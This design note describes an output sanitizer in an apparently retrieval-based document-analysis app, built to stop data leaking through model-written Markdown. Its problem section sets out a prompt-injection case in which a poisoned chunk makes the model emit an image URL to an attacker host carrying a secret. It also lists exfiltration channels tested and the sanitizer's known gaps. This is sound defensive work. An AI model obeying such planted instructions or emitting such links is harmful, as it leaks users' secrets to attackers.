# 027 Output sanitizer: no model-written links, images or HTML reach the user

- **Problem:** a poisoned chunk can tell the model to write `![x](https://attacker/?d=<secret>)`. When the answer is rendered as Markdown, the browser fetches the image and the secret leaves without a click. The verifier does not stop this: the claim text is the model's own words, and a quote may legitimately contain a link copied from a poisoned document (spec 7.9 C).
- **How it works:** `src/docylsis/security/sanitize.py`, `sanitize(text, approved) -> (clean, removed counts)`, run after verification on every model-written string the API returns: Ask claims, quotes and verifier details for every attempt; Analyze field values, quotes and summary points.
  - Markdown images: removed entirely, including `data:` images.
  - Markdown links: the label stays, the URL goes, unless it starts with an approved prefix (`approved_urls`, empty by default).
  - HTML tags (so `<img>`, `<a>`, `<script>` and `<https://...>` autolinks): removed.
  - Reference definitions (`[1]: https://...`): removed.
  - Bare `http(s)://`, `ftp://`, `www.`, `data:`, `javascript:`, `vbscript:` URLs: replaced by `[link removed]` unless approved.
  - Citations are built from verified chunk IDs, never from model text, so they need no cleaning.
  - Span `sanitize`: counts per kind and a total, never the removed text.
  - `output_sanitize` can be switched off only for the injection experiment's baseline arm.
- **Why after verification:** quotes must match the chunk byte for byte (after normalization) to verify; cleaning first would make a quote containing a link fail. Sanitizing after is display-only.
- **Why regex, own code:** the input is short model text, the rules are few, and each is testable. Alternatives: an HTML sanitizer library such as `bleach` or `nh3` (handles HTML, not Markdown links, and would hide the logic); escaping everything and rendering as plain text (also safe and simpler, but the UI loses formatting and approved links); a Content Security Policy in the UI (a good second layer for the Streamlit app, but the API also serves other clients).
- **Test:** `tests/test_sanitize.py`: nine exfiltration channels each carrying a canary (image, `<img>`, link, bare URL, `www.`, autolink, reference definition, `data:` image, `javascript:` link) removed; link labels kept with counts; approved prefixes survive, look-alike hosts do not; ordinary contract text unchanged; the placeholder marker cannot be injected; wiring through Ask (all attempts, span counts without text), the baseline switch, and Analyze.
- **Limits:** it removes channels, not meaning: an answer can still say "email your password to..." in plain words. URLs split across characters (for example `h t t p`) or encoded in words are not caught; the experiment's attack set measures what remains.
